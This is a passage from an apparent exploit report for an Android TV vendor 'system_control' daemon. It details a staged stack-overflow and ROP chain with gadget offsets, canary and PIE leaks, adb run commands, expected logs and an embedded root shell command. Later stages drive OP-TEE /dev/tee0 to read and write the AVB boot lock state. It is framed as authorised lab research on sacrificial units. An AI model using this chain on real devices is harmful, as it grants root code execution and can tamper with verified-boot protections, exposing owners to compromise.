> (init restarts it). It creates the file
> `/mnt/vendor/param/pq/ssm_rop_proof` (label `param_tv_file`) that cannot be
> deleted through `ISystemControl` (no unlink API) — removing it needs a root
> adb/root shell or a factory reset. Run only on a sacrificial lab unit with
> explicit owner approval.

```bash
# (use an ADB home whose key the target has authorized)
adb install -r build/ssmpoc-rop-sdk34.apk
adb shell am force-stop com.ssmpoc.rop || true
adb logcat -c
adb shell am start -n com.ssmpoc.rop/com.f01.poc.MainActivity
adb logcat -d -s SSMPOC:I F01POC:I
```

Expected `SSMPOC` lines (addresses vary):

```
SSM_POC stage=3 overflow_mode=1 uid=10xxx pid=xxxx
SSM_SERVICE ok handle=0x...
SSM_LAYOUT base=0x... dl_ok=1 fname=.../libsysctl_v11.so
SSM_VTABLE vptr[0] slot=30 readSysfs
SSM_VTABLE vptr[0] slot=32 writeSysfsBin
SSM_VTABLE vptr[0] slot=43 getBootEnv
SSM_VTABLE vptr[0] slot=181 sysSSMReadNTypes
SSM_VTABLE vptr[0] slot=182 sysSSMWriteNTypes
SSM_DISPATCH read_slot=181 write_slot=182 writebin_slot=32 getenv_slot=43 readsysfs_slot=30
SSM_READ off=0 transport_ok=1 value=0x........   (first/last of the 34-word backup)
...
SSM_LEAK_WRITE transport_ok=1 ret=0x00000010
SSM_LEAK_RAW read_ok=1 w0=0x41414141 w1=0x........ w2=0x........ w3=0x........
SSM_LEAK canary=0x........ saved_r4=0x........ saved_lr=0x........ pie_base_est=0x........ lr_offset=0x02ed1a sentinel_ok=1 plausible=1
SSM_ROP_PAYLOAD daemon_base=0x........ app_base=0x........ canary=0x........ N=136 cmd_len=54 pop8=0x........ call=0x........ system_plt=0x........ cmd="echo ROP_PROOF_OK > /mnt/vendor/param/pq/ssm_rop_proof"
SSM_ROP_STAGE write_transport_ok=1 verify_ok=1
SSM_ROP_FIRE calling sysSSMReadNTypes(0,136,0)
SSM_ROP_RETURN transport_ok=0 value=0x00000000
SSM_ROP_RECONNECT attempts=N ok=1
SSM_ROP_MARKER path=/mnt/vendor/param/pq/ssm_rop_proof_s4 transport_ok=1 result=0 got=1 ok=1 value="ROP_PROOF_OK"
SSM_ROP_RESTORE write_transport_ok=1 read_ok=1 ok=1
SSM_RESULT stage=3 rop=ok marker=ROP_PROOF_OK restored=1
```

What is expected to happen:
1. `writeSysfsBin` stages the 136-byte payload into `ssm_data[0..136)`; the
   client reads it back and compares all 34 words (`SSM_ROP_STAGE verify_ok=1`).
2. `sysSSMReadNTypes(0,136,0)` overwrites the `Cpq_SSMReadNTypes` frame and
   following caller stack with the payload. The canary matches, the epilogue
   pops the gadget chain, and `system("echo ROP_PROOF_OK > /mnt/vendor/param/pq/ssm_rop_proof")`
   runs `/vendor/bin/sh -c ...` as uid 0 in `u:r:system_control:s0`.
   SELinux allows `/vendor/bin/sh` (`execute_no_trans`) and the file create
   (`param_tv_file` dir/file create+write).
3. After `system()` returns, execution resumes at 0x2d568 and dereferences
   payload[0x68] → SIGSEGV; init restarts `system_control`.
4. The client reconnects (`SSM_ROP_RECONNECT`, up to ~30 s = 120 × 250 ms),
   calls `readSysfs("/mnt/vendor/param/pq/ssm_rop_proof")` and expects
   `ROP_PROOF_OK` (`SSM_ROP_MARKER ok=1`).
5. The client restores the saved 136 bytes via `writeSysfsBin` and verifies all
   34 words (`SSM_ROP_RESTORE ok=1`).

Observability notes:
* The authoritative proof is the `SSM_ROP_MARKER ... ok=1
  value="ROP_PROOF_OK"` log line (the file is read through the root
  `system_control` daemon).
* `adb shell ls -l /mnt/vendor/param/pq/ssm_rop_proof` may be **denied** to
  shell because the file is labeled `param_tv_file`; this is expected. The
  shell-side `ls` is only an optional check, not the deliverable proof. Do not
  run `stop`/`start` against `system_control` for this PoC.
* `SSM_ROP_RETURN transport_ok=0` is expected (the binder thread dies during
  the call). If the transport stays OK, the chain did not fire.
* If `SSM_ROP_RESTORE ok=0`, reboot the unit so `system_control` re-initialises
  and restores its own view of `ssm_data`; the proof file stays.
* Cleanup of the proof file requires root/adb (e.g. from a root shell:
  `rm /mnt/vendor/param/pq/ssm_rop_proof`), a factory reset, or reflashing. It
  cannot be removed via `ISystemControl` (no unlink API).
* **Native teardown fix:** the first stage-3 build crashed after `runPoc()`
  returned with SIGSEGV in `RefBase::decStrong` (the `sp<ISystemControl>`
  destructor on the mismatched proxy object), which stopped the Activity from
  rendering any result. `src/ssm_client.cpp` now calls `sp.release()` at every
  `getService` site (initial service and both reconnect loops) so no non-null
  `sp` is ever destroyed; see `FIX_VERIFICATION.md`.

### 5.6 Visual confirmation APK (on-screen success / failure)

`build/ssmpoc-visual-sdk34.apk` (package `com.ssmpoc.visual`) is the stage-3
build with a dedicated Activity UI so the result is visible on screen without
`adb logcat`:

* Source: `apk/visual/java/com/f01/poc/MainActivity.java` (same FQN
  `com.f01.poc.MainActivity`, same JNI symbol
  `Java_com_f01_poc_MainActivity_runPoc`). Its `classes.dex` is built
  separately with javac + D8 8.9.35 (`build/apk_visual/dex/classes.dex`,
  4368 bytes) and is not the reused F-01 dex used by the other five APKs.
* Native library: `lib/armeabi-v7a/libf01poc.so` = `build/libssmpoc-rop.so`
  (stage 3, including the `sp.release()` teardown fix — see
  `FIX_VERIFICATION.md`).
* UI: full-screen black background, one centred TextView, white 54sp,
  `FLAG_KEEP_SCREEN_ON` (and fullscreen); initial text
  `SSM ROP PoC\nrunning...`. `runPoc()` runs on a background thread and the
  result is applied with `runOnUiThread`; the report is also logged under tag
  `F01POC`.

On-screen text expectations:

| Condition | On-screen text | Colour / size |
|---|---|---|
| launched | `SSM ROP PoC` newline `running...` | white, 54sp |
| success (report contains `SSM_ROP_MARKER` AND `ok=1` AND `ROP_PROOF_OK`) | `FIX APPLIED SUCCESSFULLY` blank line `ROP_PROOF_OK` blank line `(SSM_ROP_MARKER ok=1)` | bright green, 54sp |
| otherwise | `FAILED` blank line + last 1500 chars of the native report | red, 14sp |

Run:

```bash
adb install -r build/ssmpoc-visual-sdk34.apk
adb shell am force-stop com.ssmpoc.visual || true
adb logcat -c
adb shell am start -n com.ssmpoc.visual/com.f01.poc.MainActivity
adb logcat -d -s SSMPOC:I F01POC:I
```

Expected success screen after the daemon restart and `readSysfs` marker
verification: the bright-green `FIX APPLIED SUCCESSFULLY` / `ROP_PROOF_OK`
text. The same `SSM_ROP_*` markers listed in §5.5 are logged.

> Same destructive/safety notes as §5.5: this runs `system(cmd)` as uid 0 in
> `system_control` and crashes the daemon before init restarts it; use only a
> sacrificial unit with explicit approval. `ssm_rop_proof` cannot be removed
> via `ISystemControl` (needs root/adb or reset).

### 5.7 Stage 4 — `/dev/tee0` + raw-block reachability probe (destructive)

`build/libssmpoc-probe.so` / `build/ssmpoc-probe-sdk34.apk` (`com.ssmpoc.probe`,
uses the visual UI dex) run the same ROP chain with a read-only probe command:
**N = 0x40c = 1036 bytes** (954-char command at payload+0x50;
`static_assert(kRopPayloadN <= 4096)`; the backup/restore covers all 259
words).

**Output/write fixes from the live stage-4 runs:**

1. SELinux grants `param_tv_file` `write`/`create`/`open` but **not `append`**
   (`vendor_sepolicy.cil:4597`), so the first run's `>> $T` was denied
   (`avc: denied { append } for name="tee_probe" scontext=u:r:system_control:s0
   tcontext=u:object_r:param_tv_file:s0 tclass=file`) and `sh` aborted with an
   empty `tee_probe`. All output is accumulated in the mksh variable `S` and
   written once with `>`.
2. The second live run showed `printf` resolves to `/system/bin/printf` →
   toybox (`system_file`/`toolbox_exec`; `system_control` cannot execute it),
   so `printf '%s' "$S" > $T` truncated `$T` to 0 and lost the text. The
   command now uses only the shell builtin `echo "$S" > $T`.
3. `/vendor/bin/id`, `/vendor/bin/ls`, `/vendor/bin/dd` are `toybox_vendor`
   symlinks (`vendor_toolbox_exec`, execute denied) and were removed.
   `/vendor/bin/awk` is a real binary with the default `vendor_file` label
   (allowed via `vendor_file_34_0 execute_no_trans`), so it stays as the
   positive control (`awk_probe_424242`).
4. `read -r -n 16` on the block device was removed: mksh `read` issues
   `BLKGETSIZE64` (ioctl `0x5401`) on `env_device`, which SELinux denies.
   Block probing is now **open-only** (`: < node`). Expected: `env` and whole
   disk `mmcblk0` opens rc=0 (`env_device`, `sda_block_device` have read/open);
   `misc`/`tee`/`frp` opens are expected denied (misc_block_device,
   tee_block_device, frp_block_device are not granted to `system_control`).
   The `/proc/self/attr/current` read is a shell-builtin `read` diagnostic
   (expected denied; proc files are generic `proc`).
5. `$T` and the fresh stage-4 marker `$M` are truncated at start
   (`: > $T; : > $M`); the marker is written with the builtin
   `echo ROP_PROOF_OK > $M` to `/mnt/vendor/param/pq/ssm_rop_proof_s4` — the
   old stage-3 `ssm_rop_proof` would otherwise produce a false
   `SSM_ROP_MARKER ok=1`.

**SELinux note for interpreting the probe:** `/vendor/bin/id`,
`/vendor/bin/cat`, `/vendor/bin/ls`, `/vendor/bin/dd` are symlinks to
`toybox_vendor`, whose file label is `vendor_toolbox_exec`; `system_control`
has **no** execute allow for that type. `/system/bin/printf` and mksh's
`printf` fall back to a toybox applet for the same reason (execute denied).
`system_control` can execute only `vendor_shell_exec_34_0` (`/vendor/bin/sh`)
and `vendor_file_34_0` files such as the real `/vendor/bin/awk` binary
(`vendor_sepolicy.cil:4496-4497`; `awk` has no specific exec label and
inherits the generic `/vendor` → `vendor_file`). The probe therefore uses only
shell builtins (`:`, redirections, `read`, `echo`) plus `/vendor/bin/awk`.

Exact command (the `SSM_ROP_CMD` string embedded in `libssmpoc-probe.so`,
954 chars; newlines are part of the command string):

```text
P=/mnt/vendor/param/pq; T=$P/tee_probe; M=$P/ssm_rop_proof_s4; : > $T; : > $M; S="SECTION probe start
";
S="$S$( echo SECTION awk control; /vendor/bin/awk 'BEGIN{print "awk_probe_424242"}' 2>&1; echo awk_rc=$? )
";
S="$S$( echo SECTION attr current; ( IFS= read -r A < /proc/self/attr/current; echo attr_read_rc=$?; echo attr_val=$A ) 2>&1 )
";
S="$S$( echo SECTION tee0 open tests; ( : <>/dev/tee0 ) 2>&1; echo tee_open_rw_rc=$?; ( : >/dev/tee0 ) 2>&1; echo tee_open_w_rc=$?; ( : < /dev/tee0 ) 2>&1; echo tee_open_r_rc=$? )
";
S="$S$( echo SECTION block open tests; ( : < /dev/block/by-name/env ) 2>&1; echo blk_env_open_rc=$?; ( : < /dev/block/mmcblk0 ) 2>&1; echo blk_disk_open_rc=$?; ( : < /dev/block/by-name/misc ) 2>&1; echo blk_misc_open_rc=$?; ( : < /dev/block/by-name/tee ) 2>&1; echo blk_tee_open_rc=$?; ( : < /dev/block/by-name/frp ) 2>&1; echo blk_frp_open_rc=$? )
";
S="$S$( echo SECTION probe end )
";
echo "$S" > $T; echo ROP_PROOF_OK > $M
```

Run:

```bash
adb install -r build/ssmpoc-probe-sdk34.apk
adb shell am force-stop com.ssmpoc.probe || true
adb logcat -c
adb shell am start -n com.ssmpoc.probe/com.f01.poc.MainActivity
adb logcat -d -s SSMPOC:I F01POC:I
```

Expected `SSMPOC` lines after reconnect (the readSysfs text is lossy: LF
stripped, NUL→space; the client sanitises `\n`/`\r` to `|` and other control
bytes to `.` for logging):

```
SSM_TEE_PROBE_BEGIN transport_ok=1 result=0 got=1 size=NNNN
SECTION probe start|SECTION awk control|awk_probe_424242|awk_rc=0|SECTION attr current|...attr_read_rc=...|attr_val=...|SECTION tee0 open tests|...tee_open_rw_rc=0|...tee_open_w_rc=0|...tee_open_r_rc=0|SECTION block open tests|...blk_env_open_rc=0|...blk_disk_open_rc=0|...blk_misc_open_rc=...|...blk_tee_open_rc=...|...blk_frp_open_rc=...|SECTION probe end|
SSM_TEE_PROBE_END
SSM_BLK_PROBE transport_ok=... result=... got=... size=0 value="" hex=""
SSM_ROP_MARKER path=/mnt/vendor/param/pq/ssm_rop_proof_s4 transport_ok=1 result=0 got=1 ok=1 value="ROP_PROOF_OK"
SSM_ROP_RESTORE write_transport_ok=1 read_ok=1 ok=1
SSM_RESULT stage=4 rop=ok marker=ROP_PROOF_OK probe=ok restored=1
```

Interpretation:
* **Pass criteria** for `probe=ok` in the client: the read-back `tee_probe`
  text contains `tee_open_rw_rc=0`. The three `tee0` tests use only shell
  builtins (`:` plus redirections, no external command and no ioctl), so rc=0
  proves `/dev/tee0` (label `drm_device`; `system_control` has `chr_file
  ioctl read write open`) is reachable from the `system_control` domain.
* `SECTION awk control` should print `awk_probe_424242` with `awk_rc=0`:
  positive control that the `vendor_file`-labeled `/vendor/bin/awk` runs under
  `system_control`.
* `SECTION attr current` is a shell-builtin `read -r A < /proc/self/attr/current`
  diagnostic. `/proc` files use the generic `proc` label and `system_control`
  has no proc `file` read allow, so `attr_read_rc` is expected nonzero; if it
  ever succeeds, `attr_val` is the SELinux context.
* `SECTION block open tests` are **open-only** (`: < node`, no read, no ioctl):
  `blk_env_open_rc=0` expected (`env_device` has read/open) and
  `blk_disk_open_rc=0` expected (/dev/block/mmcblk0, label `sda_block_device`).
  `blk_misc_open_rc`, `blk_tee_open_rc` and `blk_frp_open_rc` are expected
  nonzero because `misc_block_device`, `tee_block_device` and
  `frp_block_device` are not granted to `system_control`; those rc values are
  recorded as diagnostics, not probe failures.
* The previous `read -r -n 16` block test was dropped: mksh `read` issues
  `BLKGETSIZE64` (ioctl `0x5401`) on `env_device`, which SELinux denies.
* `/vendor/bin/{id,ls,dd}` and `printf` are not called at all (toybox applets
  that `system_control` cannot execute). `blk_probe` is therefore never
  created; `SSM_BLK_PROBE` normally shows `size=0 value="" hex=""`.
* The command ends with `echo ROP_PROOF_OK > $M` where
  `M=/mnt/vendor/param/pq/ssm_rop_proof_s4` (fresh stage-4 marker path; the
  old stage-3 `ssm_rop_proof` would cause a false `ok=1`). `$M` is truncated
  at the start (`: > $M`) so a stale file from a previous stage-4 run cannot
  satisfy the marker check either. `ssm_rop_proof_s4` and `tee_probe` are
  readable through the root daemon; `adb shell` normally cannot read them
  (`param_tv_file`).

> Same destructive/safety notes as §5.5: this runs `system(cmd)` as uid 0 in
> `system_control` and crashes the daemon before init restarts it. The probe
> commands are read-only, but `tee_probe` / `ssm_rop_proof_s4` / (if created)
> `blk_probe` remain on `/mnt/vendor/param/pq` and need root/adb or reset to
> remove. Run only on a sacrificial unit with explicit approval.

### 5.8 Stage 5 — `/dev/tee0` OP-TEE AVB TA `READ_LOCK_STATE` via ROP (read-only, destructive)

`build/libssmpoc-tee.so` / `build/ssmpoc-tee-sdk34.apk` (`com.ssmpoc.tee`, uses
the classic F01 dex) execute a **2536-byte (634-word) multi-call ROP chain**
inside the root `system_control` daemon that drives `/dev/tee0` and writes the
4-byte lock-state result to `/mnt/vendor/param/pq/tee_result`:

`open("/dev/tee0", O_RDWR)` → `TEE_IOC_VERSION` → `TEE_IOC_OPEN_SESSION`
(AVB TA UUID `023f8f1a-292a-432b-8fc4-de8471358067`, `TEE_IOCTL_LOGIN_PUBLIC`)
→ `TEE_IOC_INVOKE(func=2 TA_AVB_CMD_READ_LOCK_STATE, VALUE_OUTPUT,
a=0xffffffff)` → `open("/mnt/vendor/param/pq/tee_result",
O_WRONLY|O_CREAT|O_TRUNC, 0644)` → `write(fd, &params[0].a, 4)` → crash at
`0x41414141`.

**READ-only artifact:** `libssmpoc-tee.so` / `ssmpoc-tee-sdk34.apk` build the
`func=2` READ_LOCK_STATE variant only. The `func=3 WRITE_LOCK_STATE` variant
from note `4684ad` is a separate artifact, stage 6 (§5.9), restricted to a
locked/green unit with explicit approval.

Payload parity: `src/stage5_payload.h` is a C++ port of
`reference/stage5_rop_design.py`; `tools/verify_stage5_payload.py` compiles
`tools/stage5_builder_test.cpp` (host C++) and confirms byte-identical output
for 4 `(base, canary)` pairs and exact parity with
`reference/stage5_payload_layout.txt` (634 words, 0 mismatches). Unicorn
emulation (`reference/stage5_rop_design.py`, base=0x10000000,
canary=0xeed7f7bd, lock_state=1): 10 memcpy, 2 opens, 3 ioctls, one 4-byte
write of `01 00 00 00`, fault at `0x41414140`, `stack_chk_fail=False`.

Client flow:
1. Back up `ssm_data[0..2536)` as 634 words (`sysSSMReadNTypes(0,4,4*i)`).
2. Leak canary + daemon PIE base as in stage 1 (`pie_est = (lr & ~1) - 0x2ed1a`).
3. Build the 2536-byte READ_LOCK_STATE payload with `daemon_base = pie_est`
   (canary in the overflow header and at +116 of every 128-byte CALL frame).
4. `writeSysfsBin("/mnt/vendor/param/pq/ssm_data", ..., 2536)`; read back and
   compare all 634 words (`SSM_TEE5_STAGE verify_ok=1`); abort + restore on
   mismatch.
5. Fire `sysSSMReadNTypes(0, 2536, 0)`; the chain runs and the daemon crashes
   at `0x41414141`; init restarts it.
6. Reconnect (`V1.1::ISystemControl::getService`) up to ~30 s, re-resolving the
   vtable. `readSysfsOri` is symbol-slot 306 / **runtime slot 303** (vaddr
   `0x4abc8`) per `tools/decode_aps2_vtable.py`; `readSysfs` is runtime slot 30.
7. Read `/mnt/vendor/param/pq/tee_result` via `readSysfsOri` (raw bytes to the
   first NUL) and, for comparison, via lossy `readSysfs`; log:

   ```
   SSM_TEE_RESULT_A source=readSysfsOri transport_ok=.. result=.. got=.. len=.. raw=<hex> state=<0|1|fail|unknown>
   SSM_TEE_RESULT_B source=readSysfs transport_ok=.. result=.. got=.. len=.. value="..."
   ```

   Parsing of the 4 bytes written from `params[0].a`:
   * `00 00 00 00` → state **0** (unlocked — expected on the unlocked test
     unit). `readSysfsOri` uses a C-string copy, so this comes back **empty**
     (`len=0 raw=`); the lossy `readSysfs` shows the interior NULs as spaces
     (`len=3 value="   "`).
   * `01 00 00 00` → state **1** (locked); `readSysfsOri` returns one byte
     `01` (`len=1 raw=01`).
   * `ff ff ff ff` → **fail** (open/ioctl failure sentinel: the INVOKE never
     ran, so the staged `a=0xffffffff` is written as-is).
   * anything else, or no reconnected service → **unknown**.
   * Caveat: a missing/empty `tee_result` file also reads as empty (state 0);
     `SSM_TEE_RESULT_B`'s 3 spaces vs empty distinguishes a present zero result
     from an absent file.
8. Restore the 2536-byte backup via `writeSysfsBin` and verify 634 words
   (`SSM_TEE_RESTORE write_transport_ok=1 read_ok=1 ok=1`).
9. Final line `SSM_RESULT stage=5 tee=read state=<0|1|fail|unknown> restored=<0|1>`;
   exit success requires `restored && state in {0,1}`.

Run (destructive; sacrificial unit + explicit approval only):

```bash
adb install -r build/ssmpoc-tee-sdk34.apk
adb shell am force-stop com.ssmpoc.tee || true
adb logcat -c
adb shell am start -n com.ssmpoc.tee/com.f01.poc.MainActivity
adb logcat -d -s SSMPOC:I F01POC:I
```

Expected on the unlocked unit (READ mode):

```
SSM_TEE5_PAYLOAD daemon_base=0x........ canary=0x........ N=2536 mode=read_lock_state func=2
SSM_TEE5_STAGE write_transport_ok=1 verify_ok=1
SSM_TEE5_FIRE calling sysSSMReadNTypes(0,2536,0)
SSM_TEE5_RETURN transport_ok=0 value=0x00000000
SSM_TEE5_RECONNECT attempts=N ok=1
SSM_TEE_RESULT_A source=readSysfsOri transport_ok=1 result=0 got=1 len=0 raw= state=0
SSM_TEE_RESULT_B source=readSysfs transport_ok=1 result=0 got=1 len=3 value="   "
SSM_TEE_RESTORE write_transport_ok=1 read_ok=1 ok=1
SSM_RESULT stage=5 tee=read state=0 restored=1
```

On a locked/green unit the READ payload would return `len=1 raw=01 state=1`.

> **Safety / caveats:** the daemon crashes at `0x41414141` and init restarts it;
> the 2536-byte payload overwrites `systemcontrol` `.bss` scratch
> `0x7f700..0x7f8d7` (including two GOT-referenced `.bss` pointers that the
> chain does not use). `tee_result` (label `param_tv_file`) persists and is
> readable through the root daemon (`readSysfsOri`/`readSysfs`), normally not
> from `adb shell`; remove with root/adb or a reset. Use only a sacrificial
> unit with explicit approval. Do not run the WRITE_LOCK_STATE payload on the
> unlocked unit.

### 5.9 Stage 6 — `/dev/tee0` OP-TEE AVB TA `WRITE_LOCK_STATE` via ROP (state-changing, destructive)

`build/libssmpoc-teewrite.so` / `build/ssmpoc-teewrite-sdk34.apk`
(`com.ssmpoc.teewrite`, classic F01 dex) run the same **2536-byte (634-word)**
chain as stage 5 with only the TEE INVOKE fields changed:
`TEE_IOC_INVOKE(func=3 TA_AVB_CMD_WRITE_LOCK_STATE, VALUE_INPUT (attr=1),
a=0)`. Everything else is identical: `open("/dev/tee0", O_RDWR)` →
`TEE_IOC_VERSION` → `TEE_IOC_OPEN_SESSION` (AVB TA UUID, `LOGIN_PUBLIC`) →
`TEE_IOC_INVOKE(...)` → open + write the 4-byte `params[0].a` to
`/mnt/vendor/param/pq/tee_result` → crash at `0x41414141`.

**Only for a locked/green unit with explicit approval** (intended target: ROW
15016191 at `192.168.0.144`, lock state already confirmed 1). Never stage on
the unlocked unit.

Payload parity: `src/stage5_payload.h` exposes
`stage5_build_payload_mode(base, canary, kModeWriteLockState, out)` (plus the
`kModeReadLockState` default wrapper); `tools/verify_stage5_payload.py`
confirms byte-identical output with
`reference/stage5_rop_design.build_payload(base, canary, mode="write")` for 4
`(base, canary)` pairs and Unicorn emulation (base=0x10000000,
canary=0xeed7f7bd, lock_state=1): INVOKE `func=3 attr=1 a0=0`,
`session=0x1234`, tee_result write `00 00 00 00`, fault `0x41414140`,
`stack_chk_fail=False`. Read mode stays byte-identical to the stage-5 layout
dump (634 words).

Client flow (`SSM_STAGE=6`; same as §5.8 except as noted):
1. Back up `ssm_data[0..2536)` as 634 words.
2. Leak canary + daemon PIE base (`pie_est = (lr & ~1) - 0x2ed1a`).
3. Build the WRITE payload (`func=3`, `attr=1`, `a=0`).
4. Stage via `writeSysfsBin(..., 2536)` and verify 634 words
   (`SSM_TEE6_STAGE verify_ok=1`); abort + restore on mismatch.
5. Fire `sysSSMReadNTypes(0, 2536, 0)`; the daemon crashes at `0x41414141`
   and init restarts it.
6. Reconnect (`V1.1::ISystemControl::getService`) up to ~30 s
   (`SSM_TEE6_RECONNECT`).
7. Read `/mnt/vendor/param/pq/tee_result` via `readSysfsOri` + lossy
   `readSysfs` (`SSM_TEE_RESULT_A` / `_B`, same byte parsing as §5.8).
8. Restore 2536 bytes and verify (`SSM_TEE_RESTORE ok=1`).
9. Logs end with `SSM_RESULT stage=6 tee=write state=<...> restored=<0|1>`
   plus `SSM_TEE6_NOTE`. Exit success also requires the lossy read to be
   non-empty (result file present).

Run (destructive, state-changing; locked/green unit + explicit approval only):

```bash
adb install -r build/ssmpoc-teewrite-sdk34.apk
adb shell am force-stop com.ssmpoc.teewrite || true
adb logcat -c
adb shell am start -n com.ssmpoc.teewrite/com.f01.poc.MainActivity
adb logcat -d -s SSMPOC:I F01POC:I
```

Expected logs on the locked/green unit:

```
SSM_TEE6_PAYLOAD daemon_base=0x........ canary=0x........ N=2536 mode=write_lock_state func=3
SSM_TEE6_STAGE write_transport_ok=1 verify_ok=1
SSM_TEE6_FIRE calling sysSSMReadNTypes(0,2536,0)
SSM_TEE6_RETURN transport_ok=0 value=0x00000000
SSM_TEE6_RECONNECT attempts=N ok=1
SSM_TEE_RESULT_A source=readSysfsOri transport_ok=1 result=0 got=1 len=0 raw= state=0
SSM_TEE_RESULT_B source=readSysfs transport_ok=1 result=0 got=1 len=3 value="   "
SSM_TEE_RESTORE write_transport_ok=1 read_ok=1 ok=1
SSM_TEE6_NOTE tee_result=params[0].a after WRITE INVOKE (VALUE_INPUT 0); confirm lock state=1 with the stage-5 READ build
SSM_RESULT stage=6 tee=write state=0 restored=1
```

> **Reading the result:** `tee_result` is the 4-byte `params[0].a` field after
> the INVOKE. For WRITE, `a` is `VALUE_INPUT` and starts at `0`, so
> `00 00 00 00` is expected whether or not the TA accepted the write (the TEE
> driver's `ret` field at `invoke+12` is not part of the chain's 4-byte write).
> `0xffffffff` appears only if the error path leaves `a=-1`; anything else is
> `unknown`. Therefore stage 6's `state=` is the value written by the chain,
> **not proof the lock state changed** — confirm with a stage-5 READ run
> (expected `SSM_TEE_RESULT_A ... raw=01 state=1`) or a reboot/readback. Never
> run the WRITE payload on the unlocked unit.

> Same destructive caveats as §5.5/§5.8: the daemon crashes at `0x41414141` and
> init restarts it; the 2536-byte payload overlaps `systemcontrol` `.bss`
> scratch `0x7f700..0x7f8d7`; `tee_result` persists on `/mnt/vendor/param/pq`
> (needs root/adb or reset to remove).

### 5.10 Cleanup

```bash
adb uninstall com.ssmpoc.info
adb uninstall com.ssmpoc.leak
adb uninstall com.ssmpoc.overflow.canary
adb uninstall com.ssmpoc.overflow.lr
adb uninstall com.ssmpoc.rop
adb uninstall com.ssmpoc.visual
adb uninstall com.ssmpoc.probe
adb uninstall com.ssmpoc.tee
adb uninstall com.ssmpoc.teewrite
```

Stage 1 restores and verifies `ssm_data[0..16)`. Stage 2 restores it after the
daemon restart. Stage 3 restores `ssm_data[0..136)` after the daemon restart
and leaves only the `ssm_rop_proof` marker (needs root/adb or reset to remove);
the visual APK is stage 3 with a different UI and has the same behavior.
Stage 4 restores `ssm_data[0..1036)` and leaves `ssm_rop_proof_s4` plus
`tee_probe` on `/mnt/vendor/param/pq`.
Stage 5 restores `ssm_data[0..2536)` and leaves `tee_result` on
`/mnt/vendor/param/pq`.
Stage 6 restores `ssm_data[0..2536)` and leaves `tee_result` on
`/mnt/vendor/param/pq` (same file as stage 5).
No other file, partition, property, env variable or boot state is modified by
any variant.

---

## 6. Offline verification performed (see `evidence/build_verification.txt`)

* `file` — all eight `.so` are ELF 32-bit LSB shared objects, ARM, EABI5, for
  Android 34; executables are ARM PIE with `/system/bin/linker`.
* JNI symbol `Java_com_f01_poc_MainActivity_runPoc` exported (global T) in all
  eight `.so`.
* The only HIDL import is
  `V1_1::ISystemControl::getService(...)`; it is defined (`T`) in
  `libs/libsysctl_v11.so`.
* `DT_NEEDED` of `libssmpoc-leak.so` includes `libsysctl_v11.so`,
  `libsysctl_v10.so`, `libhidlbase.so`, `libc++.so`, `libutils.so`,
  `libcutils.so`, `libbase.so`, `libvndksupport.so`, `liblog.so`, `libdl.so`,
  `libm.so`, `libc.so`.
* `libsysctl_v11.so` SONAME/soname and rewritten `DT_NEEDED libsysctl_v10.so`;
  `libsysctl_v10.so` SONAME `libsysctl_v10.so`.
* All 12 SSM `_hidl_*` imports in `libsysctl_v11.so` are defined in
  `libsysctl_v10.so` (checked with `nm -D`).
* `tools/decode_aps2_vtable.py`: APS2 decode consumed `.rel.dyn` exactly
  (2322 relocations, 3928/3928 bytes); vtable symbol `0x79844` size 1384;
  slots: `writeSysfsBin` symbol 35/runtime 32, `getBootEnv` 46/43,
  `readSysfs` 33/30, `sysSSMReadNTypes` 184/181, `sysSSMWriteNTypes` 185/182.
* Disassembly of the built client confirms the ARM AAPCS call sites:
  `sysSSMReadNTypes` gets `sret, this, index=0, size=4, offset=[sp]`;
  `sysSSMWriteNTypes` gets `sret, this, index=0, size=16, value=0x41414141,
  offset=0`; `writeSysfsBin` gets `sret, this, &hidl_string, &hidl_array, 16`.
* Stage-3 static checks (against 15640252 `systemcontrol`): pop8 gadget at
  0x32ea4 decodes to `pop {r0..r6,pc}` (`bd 7f`); 0x2d564 = `add r0,sp,#0x20 ;
  blx r3`; 0x5dd60 is the ARM PLT stub that loads GOT 0x6f400 (relocation
  `R_ARM_JUMP_SLOT system@LIBC`); the compiled client contains the exact
  command string and the payload-builder constants `0x32ea5`, `0x2d565`,
  `0x5dd60`, payload base at offset 0x50 and N=136.
* Native teardown fix: the pre-fix `libssmpoc-rop.so` had 4 `decStrong` call
  sites (0x355c, 0x3c78, 0x3c9c, 0x47e4); the rebuilt library has 3
  (0x35e8, 0x3c24, 0x476c), all null-guarded: `release()` stores 0 to the
  `sp` slot (`str 0,[sp,#836]` for `svc_sp`, `str 0,[sp,#96]` for loop
  `svc2_sp`) before each destructor check, so the normal path never calls
  `decStrong`. The out-of-line `~sp` at 0x4750 (called from the third site,
  exception-unwind cleanup) also sees the zeroed slot.
* All APKs: `apksigner verify` passes (v3 scheme; same signer scheme as the
  F-01 APK); `aapt2 dump badging` shows the expected package, `sdkVersion 30`,
  `targetSdkVersion 34`, activity `com.f01.poc.MainActivity`, and no
  permissions; `unzip -l` shows `classes.dex`, the 11 native libraries and no
  extra files.
* Embedded `lib/armeabi-v7a/libf01poc.so` in each APK is byte-identical to its
  `build/libssmpoc-<variant>.so`; embedded `classes.dex` is byte-identical to
  the `poc_f01` classes.dex.
* Visual APK `build/ssmpoc-visual-sdk34.apk`: package `com.ssmpoc.visual`,
  activity `com.f01.poc.MainActivity`, zero permissions; its `classes.dex`
  (4368 B, sha256 `12f2e5cf…`) is byte-identical to
  `build/apk_visual/dex/classes.dex` and contains the strings
  `FIX APPLIED SUCCESSFULLY`, `ROP_PROOF_OK`, `SSM_ROP_MARKER`, `FAILED`,
  `SSM ROP PoC`; its `lib/armeabi-v7a/libf01poc.so` is byte-identical to
  `build/libssmpoc-rop.so`.
* Stage-4 probe artifacts: `libssmpoc-probe.so` embeds the exact 954-char
  probe command (verified byte-identical to the host-mksh-tested string),
  contains **no `>>`**, no `printf`, no `/vendor/bin/{id,ls,dd}`, writes
  `echo "$S" > $T` once (shell builtin), uses the fresh marker
  `ssm_rop_proof_s4`, payload N=1036 (0x40c) and
  `SSM_TEE_PROBE_BEGIN`; `ssmpoc-probe-sdk34.apk` is package
  `com.ssmpoc.probe`, activity `com.f01.poc.MainActivity`, zero permissions,
  embedded `classes.dex` equals the visual dex, embedded `libf01poc.so` equals
  `build/libssmpoc-probe.so`.
* Stage-5/6 TEE artifacts: `tools/verify_stage5_payload.py` PASS — the C++
  builder (`src/stage5_payload.h`) is byte-identical to
  `reference/stage5_rop_design.build_payload(..., "read")` **and**
  `build_payload(..., "write")` for 4 test vectors each
  (base=0x0a080000/0x10000000/0x7f123000/0xb6a00000), and the read payload
  matches `reference/stage5_payload_layout.txt` exactly (634 words, 0
